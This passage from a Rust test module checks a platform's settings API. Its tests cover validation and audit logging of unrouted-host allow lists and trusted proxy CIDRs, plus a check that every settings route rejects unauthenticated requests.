                r#"{"unrouted_hosts":{"allowed_hosts":["https://a.example.com"]}}"#,
                StatusCode::BAD_REQUEST,
            ),
            (
                temps_auth::Role::Admin,
                r#"{"unrouted_hosts":{"allowed_hosts":["Workers.Apps.Example.com."]}}"#,
                StatusCode::OK,
            ),
        ] {
            let now = chrono::Utc::now();
            let row = temps_entities::settings::Model {
                id: 1,
                data: AppSettings::default().to_json(),
                created_at: now,
                updated_at: now,
            };
            let db = Arc::new(
                sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Sqlite)
                    .append_query_results(vec![vec![row]; 8])
                    .append_exec_results([sea_orm::MockExecResult {
                        last_insert_id: 1,
                        rows_affected: 1,
                    }])
                    .into_connection(),
            );
            let audit = Arc::new(IdentityAudit::default());
            let state = settings_test_state(db, audit.clone());
            let request = axum::http::Request::builder()
                .method("PUT")
                .uri("/settings")
                .header(header::CONTENT_TYPE, "application/json")
                .extension(guard_principal(role))
                .extension(RequestMetadata {
                    ip_address: "127.0.0.1".into(),
                    user_agent: "test".into(),
                    headers: Default::default(),
                    visitor_id_cookie: None,
                    session_id_cookie: None,
                    base_url: "http://localhost".into(),
                    scheme: "http".into(),
                    host: "localhost".into(),
                    is_secure: false,
                })
                .body(axum::body::Body::from(payload))
                .unwrap();
            let response = configure_routes()
                .with_state(state.clone())
                .oneshot(request)
                .await
                .unwrap();
            let status = response.status();
            let body = axum::body::to_bytes(response.into_body(), 65536)
                .await
                .unwrap();
            assert_eq!(status, expected, "{}", String::from_utf8_lossy(&body));
            let audited = audit.0.lock().unwrap().iter().any(|(event, payload)| {
                let data: serde_json::Value = serde_json::from_str(payload).unwrap();
                event == "UNROUTED_HOSTS_UPDATED"
                    && data["previous"]["allowed_hosts"] == serde_json::json!([])
                    && data["new"]["allowed_hosts"]
                        == serde_json::json!(["workers.apps.example.com"])
                    && data["new"]["block"] == true
            });
            assert_eq!(audited, expected == StatusCode::OK);
            if expected == StatusCode::OK {
                let saved = state.config_service.get_settings().await.unwrap();
                assert_eq!(
                    saved.unrouted_hosts.allowed_hosts,
                    ["workers.apps.example.com"]
                );
                assert!(saved.unrouted_hosts.block, "an omitted field is kept");
            } else if expected == StatusCode::BAD_REQUEST {
                let problem: serde_json::Value = serde_json::from_slice(&body).unwrap();
                assert!(problem["detail"]
                    .as_str()
                    .unwrap()
                    .contains("https://a.example.com"));
            }
        }
    }

    #[tokio::test]
    async fn trusted_proxy_settings_validate_authorize_and_audit() {
        use tower::ServiceExt;
        for (role, payload, expected) in [
            (
                temps_auth::Role::Reader,
                r#"{"trusted_proxy_cidrs":["10.20.0.0/16"]}"#,
                StatusCode::FORBIDDEN,
            ),
            (
                temps_auth::Role::Admin,
                r#"{"trusted_proxy_cidrs":["invalid"]}"#,
                StatusCode::BAD_REQUEST,
            ),
            (
                temps_auth::Role::Admin,
                r#"{"trusted_proxy_cidrs":["0.0.0.0/0"]}"#,
                StatusCode::BAD_REQUEST,
            ),
            (
                temps_auth::Role::Admin,
                r#"{"trusted_proxy_cidrs":["10.20.1.2/16"]}"#,
                StatusCode::OK,
            ),
        ] {
            let now = chrono::Utc::now();
            let row = temps_entities::settings::Model {
                id: 1,
                data: AppSettings::default().to_json(),
                created_at: now,
                updated_at: now,
            };
            let db = Arc::new(
                sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Sqlite)
                    .append_query_results(vec![vec![row]; 8])
                    .append_exec_results([sea_orm::MockExecResult {
                        last_insert_id: 1,
                        rows_affected: 1,
                    }])
                    .into_connection(),
            );
            let audit = Arc::new(IdentityAudit::default());
            let state = settings_test_state(db, audit.clone());
            let request = axum::http::Request::builder()
                .method("PUT")
                .uri("/settings")
                .header(header::CONTENT_TYPE, "application/json")
                .extension(guard_principal(role))
                .extension(RequestMetadata {
                    ip_address: "127.0.0.1".into(),
                    user_agent: "test".into(),
                    headers: Default::default(),
                    visitor_id_cookie: None,
                    session_id_cookie: None,
                    base_url: "http://localhost".into(),
                    scheme: "http".into(),
                    host: "localhost".into(),
                    is_secure: false,
                })
                .body(axum::body::Body::from(payload))
                .unwrap();
            let response = configure_routes()
                .with_state(state.clone())
                .oneshot(request)
                .await
                .unwrap();
            let status = response.status();
            let body = axum::body::to_bytes(response.into_body(), 65536)
                .await
                .unwrap();
            assert_eq!(status, expected, "{}", String::from_utf8_lossy(&body));
            if expected == StatusCode::OK {
                assert_eq!(
                    state
                        .config_service
                        .get_settings()
                        .await
                        .unwrap()
                        .trusted_proxy_cidrs,
                    ["10.20.0.0/16"]
                );
                assert!(audit.0.lock().unwrap().iter().any(|(event, payload)| {
                    let data: serde_json::Value = serde_json::from_str(payload).unwrap();
                    event == "FORWARDED_IP_TRUST_UPDATED"
                        && data["previous_cidrs"] == serde_json::json!([])
                        && data["new_cidrs"] == serde_json::json!(["10.20.0.0/16"])
                }));
            } else if expected == StatusCode::BAD_REQUEST {
                let problem: serde_json::Value = serde_json::from_slice(&body).unwrap();
                assert_eq!(problem["title"], "Invalid Settings Configuration");
                assert!(!audit
                    .0
                    .lock()
                    .unwrap()
                    .iter()
                    .any(|(event, _)| event == "FORWARDED_IP_TRUST_UPDATED"));
            }
        }
    }

    #[tokio::test]
    async fn every_settings_route_requires_authentication() {
        use tower::ServiceExt;

        for (method, uri) in [
            ("GET", "/settings"),
            ("PUT", "/settings"),
            ("GET", "/settings/update-status"),
            ("GET", "/settings/update"),
            ("POST", "/settings/update"),
            ("POST", "/settings/update/check"),
            ("GET", "/settings/disk-status"),
            ("GET", "/v1/platform/feature-maturity"),
            ("POST", "/settings/join-token/generate"),
            ("DELETE", "/settings/join-token"),
            ("GET", "/settings/join-token/status"),
            ("POST", "/settings/enrollment-tokens"),
            ("GET", "/settings/enrollment-tokens"),
            ("DELETE", "/settings/enrollment-tokens/1"),
            ("POST", "/settings/cluster-ca/rotate"),
            ("POST", "/settings/routes/refresh"),
            ("GET", "/settings/public-ingress"),
        ] {
            let request = axum::http::Request::builder()
                .method(method)
                .uri(uri)
                .header(header::CONTENT_TYPE, "application/json")
                .body(axum::body::Body::from("{}"))
                .expect("valid request");
            let response = unauthenticated_settings_router()
                .oneshot(request)
                .await
                .expect("router is infallible");
            assert_eq!(
                response.status(),
                StatusCode::UNAUTHORIZED,
                "{method} {uri}"
            );
        }
    }
}
